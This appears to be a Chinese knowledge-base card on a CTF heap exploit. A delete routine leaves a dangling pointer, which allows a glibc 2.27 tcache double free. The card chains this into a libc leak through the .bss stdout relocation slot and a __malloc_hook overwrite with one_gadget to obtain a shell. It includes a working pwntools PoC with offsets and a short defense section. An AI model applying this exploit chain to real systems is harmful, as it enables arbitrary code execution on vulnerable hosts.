---
id: binary-pwn-heap-tcache-dup-bss-stdout-copyreloc-leak-malloc-hook-onegadget
title: free 只清标志不清指针的 double free：tcache dup 伪造 .bss 分配泄 stdout 拷贝重定位指针，投毒 __malloc_hook 写 one_gadget
type: scenario
domain: binary
path: binary/pwn/heap
technique: tcache-dup-bss-stdout-copyreloc-leak-malloc-hook-onegadget
tags:
- pwn
- heap
- tcache
- double-free
- malloc-hook
- one-gadget
- libc-leak
- stdout
- glibc-2.27
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: verifier-V1266
  verified_at: '2026-12-14T18:37:21+08:00'
  notes: 已对照原文核对：delete 只清 level 标志不置空 lifelist/name 指针导致同索引可重复 free、glibc 2.27 tcache dup、fake=0x6020E0-0x20-0x30-0x6 借 .bss stdout 拷贝重定位指针经 show 泄露 libc、0x60 dup 投毒 __malloc_hook-0x23 写 one_gadget、delete(2) 两次触发 malloc_printerr 内部 malloc 调用 hook 的链与原文 exp 一致。原文作者自称未理解触发原理但远程成功，卡中机制解释合理。未设 affected_versions（libc.so.6 为测试环境）。未验证点：未在本机复现 exp。
url: /docs/binary/pwn/heap/binary-pwn-heap-tcache-dup-bss-stdout-copyreloc-leak-malloc-hook-onegadget/
draft: false
kb_aliases:
- free 不置空 double free
- tcache dup
- stdout 拷贝重定位泄露
- __malloc_hook-0x23
- 重复 free 触发 malloc_hook
- life 结构体 double free
- show 泄露 .bss stdout 指针
---

## 一句话结论

删除函数只把结构体里的 alive 标志清零、不把 name 指针置空，同一索引可反复 free 形成 tcache dup（glibc 2.27 无 key 检查）；先借 dup 把一次分配引到 .bss 全局数组附近，伪造 life 结构让 show 打印 .bss 中 `stdout` 的拷贝重定位指针泄露 libc，再借 dup 把分配引到 `__malloc_hook-0x23` 写入 one_gadget，最后对同一索引连续 free，让 glibc 错误路径内部的 malloc 调用已写入的 `__malloc_hook` 拿 shell。

## 原理

- **double free 的来源**：delete 的实现是 `*(_DWORD*)lifelist[idx] = 0; free(lifelist[idx]->name);`——只清结构体首字段的 alive 标志，`lifelist[idx]` 与 name 指针都保留。再次 delete 同一索引时校验仍通过，`free(name)` 对同一指针再 free 一次。
- **tcache dup**：glibc 2.27 的 tcache_put 没有 key/重复检测。依次 free A、B、A 后 0x30 链表为 A→B→A、counts=3；随后三次 add 依次返回 A、B、A。第一次拿到 A 时写入的 name 内容即覆盖 A 的 fd（tcache next 指针），把下一跳改成任意地址——之后某次 add 就会在目标地址上分配并写入。
- **stdout 拷贝重定位泄露**：二进制若直接引用 `stdout` 这个 libc 数据符号，链接器会做拷贝重定位，在自身 .bss 生成一个槽存放 `_IO_2_1_stdout_` 的地址。把 dup 的 fd 指向该 .bss 槽附近，借任意分配改写 life 结构/name 指针，使 show 把该槽内容当字符串打印；读出的 8 字节减 `_IO_2_1_stdout_` 偏移即得 libc base。原文 fake 指针取 `0x6020E0-0x20-0x30-0x6`，写入 `'a'*0x20+'b'*5` 后 show 在 "bbbbb" 标记后回显该指针。
- **投毒 __malloc_hook**：对 0x60 尺寸再 free A、B、A 构造 dup，把 fd 改成 `__malloc_hook-0x23`。tcache_get 不校验目标处的 size 字段，直接返回该指针；payload `'c'*0x10 + 'd'*3 + p64(one_gadget)` 偏移 0x13，使 one_gadget 正好写到 `__malloc_hook`。
- **重复 free 触发 hook**：对同一索引连续 free。当该 size 的 tcache 已满时块进入 fastbin，第二次 free 命中 fasttop 检测并调用 `malloc_printerr`；错误打印路径 `__libc_message` 构造消息时内部调用 libc `malloc`，`__libc_malloc` 入口先检查 `__malloc_hook`，于是已写入的 one_gadget 被调用。原文作者未解释该现象（"原理我也不清楚"），此处按 glibc 错误路径机制解释；该路径随后会 abort，属一次性触发。
- one_gadget 约束需在 `malloc_printerr` 调用栈下满足；原文列出 libc 2.27 常用 0x45216/0x4526a/0xf02a4/0xf1147，并提到本地与远程栈环境不同导致部分 gadget 只在一端成功。

## 触发条件

- delete 只清标志不清 name 指针（或可对同一索引重复 delete），同一块能二次 free。
- glibc 2.27 级 tcache：无 double free key 检查、无 safe-linking；`__malloc_hook` 存在（≤2.33）。
- 有 show/输出能力可回显伪造结构指向的内存；二进制 No PIE/Partial RELRO 更佳（原文 No PIE）。
- 目标栈环境满足所选 one_gadget 的寄存器/栈约束。

## 利用步骤

1. `free(0); free(1); free(0)` 形成 0x30 的 tcache dup；`add(0x30, p64(fake_bss))` 把 fd 改到 .bss 全局数组附近。
2. 再两次 `add(0x30)` 拿回真块与 fake 指针；在 fake 处写 `'a'*0x20 + 'b'*5` 改写 life 数组/name 指针，`show` 在标记后回显 `stdout` 拷贝重定位槽内容，算 libc base。
3. `free(6); free(7); free(6)` 形成 0x60 的 dup；`add(0x60, p64(__malloc_hook-0x23))` 改 fd；两次 `add(0x60)` 消耗真块后，下一次 add 的 name 落到 `__malloc_hook-0x23`，写 `'c'*0x10+'d'*3+p64(one_gadget)`。
4. `delete(2); delete(2)` 对同一索引连续 free 触发 `__malloc_hook` → one_gadget。

## PoC

```python
# 精简自原文 exp（Python2 + pwntools/PwnContext），索引与偏移按原文
fake = 0x6020E0 - 0x20 - 0x30 - 0x6
add(0x30, "a", "0"); add(0x30, "b", "1")
delete(0); delete(1); delete(0)              # 0x30 tcache dup
add(0x30, p64(fake), '2')                    # 改 fd 指向 .bss
add(0x30, 'a', '3'); add(0x30, 'a', '4')     # 返回 A、B
add(0x30, b'a'*0x20 + b'b'*5, '5')           # 返回 fake，改写 life 数组
show()                                       # 'bbbbb' 后回显 stdout 指针 -> libc base

ptr = malloc_hook - 0x20 - 0x3
add(0x60, "a", "6"); add(0x60, "b", "7")
delete(6); delete(7); delete(6)              # 0x60 tcache dup
add(0x60, p64(ptr), '8'); add(0x60, 'a', '9'); add(0x60, 'a', '10')
add(0x60, b'c'*0x10 + b'd'*3 + p64(one_gadget), '6')  # one_gadget 落在 __malloc_hook
delete(2); delete(2)                         # 重复 free 触发 malloc_printerr 内部 malloc -> hook
```

## 变体与关联

- 收尾机制与"double free 触发 malloc_printerr 间接触发 __malloc_hook"卡一致（该卡为 glibc 2.23 fastbin fasttop 版本），本卡是 tcache 时代的完整前置链：泄露 + tcache dup 投毒 + 重复 free 触发。
- 与 glibc 2.31 tcache counts 校验卡对比：2.27 没有 counts/entries 一致性要求，单条 dup 链即可把 fd 改成任意地址；2.31 需要至少两个同尺寸块。
- glibc 2.29+ tcache_put 写 key，需要先清 key 才能重复 free；2.32+ fd 有 safe-linking，需先泄堆地址；2.34 起 hooks 移除，改用 exit_funcs/IO 链。
- 泄露侧可与任意 .bss 拷贝重定位数据符号（stdout/stdin/stderr）配合，适用于没有 unsorted bin 泄露机会的题。

## 检测与防御

- delete 后把槽位与 name 指针都置空，避免同一索引二次进入 delete；结构体 alive 标志与指针同步清理。
- 升级 glibc：2.29+ tcache key 检测重复 free，2.32+ safe-linking 保护 fd，2.34+ 移除 malloc/free hooks。
- 编译期开启 PIE/Full RELRO 增加 .bss 与 GOT 利用难度；对 one_gadget 依赖的错误路径可关注 `malloc_printerr` 行为差异。
